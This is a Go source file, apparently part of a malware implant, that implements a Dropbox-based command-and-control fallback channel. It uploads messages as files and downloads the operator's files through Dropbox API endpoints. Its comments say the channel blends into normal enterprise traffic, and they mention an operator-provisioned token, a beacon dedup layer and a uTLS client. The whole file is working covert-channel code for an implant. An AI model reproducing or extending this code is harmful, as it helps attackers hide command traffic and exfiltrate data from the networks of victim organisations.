package lots

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"strings"
)

// DropboxBackend relays messages through files in a Dropbox folder. Post uploads
// a small text file (one message per file) via the content endpoint; Read lists
// the folder over the RPC endpoint and downloads each file. Traffic goes to
// api.dropboxapi.com / content.dropboxapi.com — Dropbox Business traffic is
// normal in many enterprise networks.
//
// Auth is an OAuth2 bearer token (files.content.write + files.content.read).
// Like the other LoTS backends this is a Priority-4 degradation fallback
// (P1-compliant), not primary transport.
//
// Rest-gaps: the implant does not run the OAuth flow or refresh the token
// (operator provisions it); Read lists the first page only (no cursor /
// list_folder/continue); downloaded files are not deleted (the Channel/Beacon
// dedup layer prevents reprocessing, at the cost of folder growth).
type DropboxBackend struct {
	Token      string       // OAuth2 access token
	Folder     string       // path prefix (default "/rd"); must start with "/"
	APIURL     string       // RPC base (default https://api.dropboxapi.com/2)
	ContentURL string       // content base (default https://content.dropboxapi.com/2)
	HTTPClient *http.Client // optional; defaults to the uTLS client
}

// NewDropboxBackend builds a Dropbox backend writing under /rd.
func NewDropboxBackend(token string) *DropboxBackend {
	return &DropboxBackend{
		Token:      token,
		Folder:     "/rd",
		APIURL:     "https://api.dropboxapi.com/2",
		ContentURL: "https://content.dropboxapi.com/2",
	}
}

func (d *DropboxBackend) Name() string { return "dropbox:" + d.folder() }

func (d *DropboxBackend) folder() string {
	f := d.Folder
	if f == "" {
		f = "/rd"
	}
	if !strings.HasPrefix(f, "/") {
		f = "/" + f
	}
	return f
}

func (d *DropboxBackend) apiCl() *http.Client     { return clientFor(d.HTTPClient, d.APIURL) }
func (d *DropboxBackend) contentCl() *http.Client { return clientFor(d.HTTPClient, d.ContentURL) }

// apiArg marshals v to the compact JSON used in the Dropbox-API-Arg header.
func apiArg(v any) string {
	b, _ := json.Marshal(v)
	return string(b)
}

func (d *DropboxBackend) Post(ctx context.Context, content string) error {
	path := d.folder() + "/" + randName()
	arg := apiArg(map[string]any{
		"path":       path,
		"mode":       "add",
		"autorename": true,
		"mute":       true,
	})
	headers := bearer(d.Token, map[string]string{"Dropbox-API-Arg": arg})
	_, err := doRaw(ctx, d.contentCl(), http.MethodPost, d.ContentURL+"/files/upload",
		"application/octet-stream", bytes.NewReader([]byte(content)), headers)
	return err
}

func (d *DropboxBackend) Read(ctx context.Context) ([]string, error) {
	var list struct {
		Entries []struct {
			Tag       string `json:".tag"`
			Name      string `json:"name"`
			PathLower string `json:"path_lower"`
		} `json:"entries"`
	}
	body := map[string]any{"path": d.folder()}
	if err := doJSON(ctx, d.apiCl(), http.MethodPost, d.APIURL+"/files/list_folder",
		bearer(d.Token, nil), body, &list); err != nil {
		return nil, err
	}

	var out []string
	for _, e := range list.Entries {
		if e.Tag != "file" {
			continue
		}
		arg := apiArg(map[string]any{"path": e.PathLower})
		headers := bearer(d.Token, map[string]string{"Dropbox-API-Arg": arg})
		data, err := doRaw(ctx, d.contentCl(), http.MethodPost, d.ContentURL+"/files/download",
			"", nil, headers)
		if err != nil {
			continue // skip a file that fails to download; try the rest
		}
		out = append(out, string(data))
	}
	return out, nil
}
